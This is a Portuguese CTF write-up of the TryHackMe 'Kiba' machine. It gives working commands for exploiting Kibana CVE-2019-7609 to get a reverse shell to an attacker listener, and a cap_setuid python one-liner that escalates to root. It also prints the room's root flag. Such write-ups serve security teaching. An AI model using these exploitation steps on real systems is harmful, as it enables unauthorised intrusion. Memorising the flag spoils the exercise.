# TryHackMe - Kiba Write-up

Write-up detalhado da máquina **Kiba** do TryHackMe.

---

# Reconhecimento

Inicialmente realizei um scan básico utilizando scripts padrão do Nmap para identificar serviços e versões em execução no alvo:

```bash
nmap 10.XX.XXX.XX -sS -sC -sV
```

### Resultado

```bash
22/tcp open  ssh   OpenSSH 7.2p2 Ubuntu
80/tcp open  http  Apache httpd 2.4.18
```

## Análise inicial

- **Porta 22:** serviço SSH disponível.
- **Porta 80:** servidor web Apache em execução.

À primeira vista o alvo parecia possuir uma superfície de ataque relativamente pequena, contendo apenas SSH e uma aplicação web exposta.

Entretanto, scans rápidos podem deixar passar serviços executando em portas menos comuns. Por esse motivo foi realizada uma enumeração mais abrangente:

```bash
nmap -p- 10.XX.XXX.XX -T4
```

### Resultado

```bash
22/tcp   open  ssh       OpenSSH 7.2p2 Ubuntu
80/tcp   open  http      Apache httpd 2.4.18
5044/tcp open  lxi-evntsvc?
5601/tcp open  http      Elasticsearch Kibana
```

## Análise

A descoberta da porta **5601** alterou completamente o foco da investigação.

Inicialmente a análise estava concentrada no servidor Apache presente na porta 80. Entretanto, aplicações como o Kibana frequentemente possuem vulnerabilidades conhecidas associadas a versões específicas.

---

# Enumeração do Kibana

Através da interface web do Kibana, acessando a seção **Management**, foi possível identificar a versão em execução.

<img width="690" height="566" alt="Kibana Version" src="https://github.com/user-attachments/assets/d72e79c8-1476-4452-82c6-557404bfe66a"/>

Após identificar a versão da aplicação, iniciei pesquisas em busca de vulnerabilidades conhecidas relacionadas a ela.

Foi identificada a vulnerabilidade **CVE-2019-7609**, uma falha de **Remote Code Execution (RCE)** que permite execução remota de comandos em versões vulneráveis do Kibana.

Para exploração foi utilizado o seguinte projeto:

```bash
git clone https://github.com/LandGrey/CVE-2019-7609.git

cd CVE-2019-7609
```

---

# Configuração do Listener

Antes de executar o exploit foi necessário configurar um listener na máquina atacante para receber a reverse shell:

```bash
nc -lnvp 9999
```

Onde:

- **9999** → porta utilizada para receber a conexão reversa

---

# Exploração

Com o listener ativo, foi executado o exploit:

```bash
python2 CVE-2019-7609-kibana-rce.py \
-u http://10.XX.XXX.XX:5601 \
-host 10.XXX.XXX.XX \
-port 9999 \
--shell
```

## Parâmetros utilizados

| Parâmetro | Descrição |
|------------|------------|
| `-u` | URL do alvo |
| `-host` | IP da interface VPN (tun0) |
| `-port` | Porta utilizada pelo listener |
| `--shell` | Solicita uma reverse shell |

### Resultado

```bash
[+] http://10.XX.XXX.XX:5601 maybe exists CVE-2019-7609 vulnerability

[+] reverse shell completely!
```

Retornando ao listener:

```bash
connect to [10.XXX.XXX.XX]
from [10.XX.XXX.XX]
```

Foi obtido acesso inicial ao sistema.

<img width="611" height="119" alt="Reverse Shell" src="https://github.com/user-attachments/assets/c1f2cf73-d771-490d-b5ed-01901b4e9b73"/>

---

# Enumeração Pós-Exploração

Após obter acesso inicial foi realizada uma busca pela primeira flag:

```bash
find / -name user.txt 2>/dev/null
```

### Resultado

```bash
/home/kiba/user.txt
```

Leitura da flag:

```bash
cat /home/kiba/user.txt
```

<img width="292" height="90" alt="User Flag" src="https://github.com/user-attachments/assets/12734a2d-2357-4474-86c0-fd1f3d62b430"/>

---

# Escalação de Privilégios

Inicialmente foi verificado se o usuário atual possuía permissões sudo:

```bash
sudo -l
```

### Resultado

```bash
Sorry, user kiba may not run sudo
```

Nenhuma permissão sudo foi encontrada.

Como alternativa, foi realizada uma enumeração das Linux Capabilities presentes no sistema:

```bash
getcap -r / 2>/dev/null
```

### Resultado

```bash
/home/kiba/.hackmeplease/python3 = cap_setuid+ep
```

## Análise

A capability:

```bash
cap_setuid+ep
```

permite alterar o UID do processo executado.

Como o binário possuía a capability necessária para modificar o UID, foi possível utilizá-lo para alterar o UID atual para **0**, correspondente ao usuário **root**.

Exploração:

```bash
./python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

### Resultado

```bash
root@kiba:/home/kiba#
```

Privilégios elevados obtidos com sucesso.

<img width="699" height="90" alt="Root Shell" src="https://github.com/user-attachments/assets/f7c09d61-1195-414c-b0bc-f29e1cd68d6a"/>

---

# Captura da Flag Root

Busca pela flag:

```bash
find / -name root.txt 2>/dev/null
```

### Resultado

```bash
/root/root.txt
```

Leitura:

```bash
cat /root/root.txt
```

Resultado:

```bash
THM{pr1v1lege_escalat1on_us1ng_capab1l1t1es}
```

---

# Conclusão

O comprometimento ocorreu devido à exposição de uma instância vulnerável do Kibana contendo a **CVE-2019-7609**, permitindo execução remota de comandos e obtenção do acesso inicial ao sistema.

Posteriormente, através da enumeração local, foi identificada uma configuração inadequada de **Linux Capabilities**, permitindo elevação de privilégios até **root**.

Esse fluxo demonstra a importância de:

- Manter aplicações atualizadas
- Restringir exposição de serviços internos
- Monitorar capabilities em sistemas Linux
- Aplicar hardening adequado em ambientes de produção

---
